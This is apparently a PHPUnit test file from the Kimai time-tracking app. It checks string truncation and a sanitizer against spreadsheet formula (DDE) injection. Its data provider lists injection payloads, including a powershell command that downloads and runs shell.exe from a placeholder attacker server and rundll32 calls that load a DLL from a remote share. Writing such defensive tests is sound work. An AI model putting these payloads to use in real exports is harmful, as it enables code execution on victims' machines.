<?php

/*
 * This file is part of the Kimai time-tracking app.
 *
 * For the full copyright and license information, please view the LICENSE
 * file that was distributed with this source code.
 */

namespace App\Tests\Utils;

use App\Utils\StringHelper;
use PHPUnit\Framework\Attributes\CoversClass;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\TestCase;

#[CoversClass(StringHelper::class)]
class StringHelperTest extends TestCase
{
    public function testEnsureMaxLength(): void
    {
        self::assertNull(StringHelper::ensureMaxLength(null, 10));
        self::assertEquals('', StringHelper::ensureMaxLength('', 10));
        self::assertSame(1, mb_strlen(StringHelper::ensureMaxLength('까깨꺄', 1)));
        self::assertSame(3, mb_strlen(StringHelper::ensureMaxLength('까깨꺄', 10)));
        self::assertSame(5, mb_strlen(StringHelper::ensureMaxLength('xxxxx', 10)));
        self::assertSame(10, mb_strlen(StringHelper::ensureMaxLength('xxxxxxxxxx', 10)));
        self::assertSame(10, mb_strlen(StringHelper::ensureMaxLength('까깨꺄꺠꺼께껴꼐꼬꽈sssss', 10)));
        self::assertSame(10, mb_strlen(StringHelper::ensureMaxLength('까깨꺄꺠꺼께껴꼐꼬꽈꼬꽈', 10)));
    }

    /**
     * @return \Iterator<int, array{string}>
     */
    public static function getDdeAttackStrings(): \Iterator
    {
        yield ['DDE ("cmd";"/C calc";"!A0")A0'];
        yield [' DDE ("cmd";"/C calc";"!A0")A0'];
        yield ["@SUM(1+9)*cmd|' /C calc'!A0"];
        yield ["-10+20+cmd|' /C calc'!A0"];
        yield ["+10+20+cmd|' /C calc'!A0"];
        yield ["=10+20+cmd|' /C calc'!A0"];
        yield ["=cmd|' /C notepad'!'A1'"];
        yield ["=cmd|'/C powershell IEX(wget attacker_server/shell.exe)'!A0"];
        yield ["=cmd|'/c rundll32.exe \\10.0.0.1\3\2\1.dll,0'!_xlbgnm.A1"];
        yield ["	=cmd|'/c rundll32.exe \\10.0.0.1\3\2\1.dll,0'!_xlbgnm.A1"];
        yield ["\t=10+20+cmd|' /C calc'!A0"];
        yield ["\r=10+20+cmd|' /C calc'!A0"];
        yield ["\n=10+20+cmd|' /C calc'!A0"];
        yield ["\r\n=10+20+cmd|' /C calc'!A0"];
        yield [PHP_EOL . "=cmd|'/c rundll32.exe \\10.0.0.1\3\2\1.dll,0'!_xlbgnm.A1"];
    }

    #[DataProvider('getDdeAttackStrings')]
    public function testSanitizeDde(string $input): void
    {
        self::assertSame("' " . $input, StringHelper::sanitizeDDE($input));
    }

    public static function getNonDdeAttackStrings(): \Iterator
    {
        yield [''];
        yield [' '];
    }

    #[DataProvider('getNonDdeAttackStrings')]
    public function testSanitizeDdeWithCorrectStrings(string $input): void
    {
        self::assertSame($input, StringHelper::sanitizeDDE($input));
    }
}
